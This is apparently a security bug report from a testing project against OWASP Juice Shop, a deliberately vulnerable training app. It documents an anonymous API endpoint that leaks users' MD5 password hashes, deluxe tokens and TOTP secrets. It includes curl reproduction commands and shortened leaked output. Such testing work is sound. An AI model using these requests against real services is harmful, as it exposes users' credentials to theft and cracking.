# JS-009 The photo wall API exposes password hashes and deluxe tokens

| Field       | Value                                                                                                                      |
| ----------- | -------------------------------------------------------------------------------------------------------------------------- |
| Severity    | S1 Critical                                                                                                                |
| Priority    | P1                                                                                                                         |
| Status      | Known (by design)                                                                                                          |
| Story       | US-30                                                                                                                      |
| OWASP       | A01:2025 Broken Access Control · API3:2023 Broken Object Property Level Authorization                                      |
| Environment | Juice Shop 20.2.0, `bkimminich/juice-shop:v20.2.0@sha256:8739101ade29358abb5469ee66ae78e582c97ed0a5543a4ad102e5fa5193526b` |
| Tracked by  | `targets/juice-shop/tests/api/data-exposure.spec.ts` (`DEFECTS.memoriesLeak`)                                              |

## Preconditions

None. No account or token is needed.

## Steps to reproduce

```bash
source docs/bugs/repro-env.sh
curl -s -w '\nHTTP %{http_code}\n' "$BASE/rest/memories" | cut -c1-600
# Which user fields come back with each photo?
curl -s "$BASE/rest/memories" | jget data.0.User
```

## Expected

Each photo carries at most the uploader's public display name. No credential material is returned.

## Actual

HTTP 200 for an anonymous request. Every memory embeds the uploader's full user row, including the MD5 `password`
hash, `deluxeToken` and `totpSecret`. On the seeded data all 10 memories include a password hash and 6 include a
non-empty deluxe token.

## Evidence

Hashes and tokens shortened here.

```text
{"status":"success","data":[{"UserId":13,"id":1,"caption":"😼 #zatschi #whoneedsfourlegs",...,"User":{"id":13,"username":"","email":"bjoern@owasp.org","password":"9283f1b2…","role":"deluxe","deluxeToken":"efe2f159…","lastLoginIp":"","profileImage":"assets/public/images/uploads/13.jpg","totpSecret":"","isActive":true,...}},...
HTTP 200
memories 10 · with password hash 10 · with deluxeToken 6
keys: id,username,email,password,role,deluxeToken,lastLoginIp,profileImage,totpSecret,isActive,createdAt,updatedAt,deletedAt
```

## Impact

Anyone on the internet gets crackable password hashes (unsalted MD5) for every user who posted a photo, plus deluxe
membership tokens. Any customer who uploads a photo joins the list.
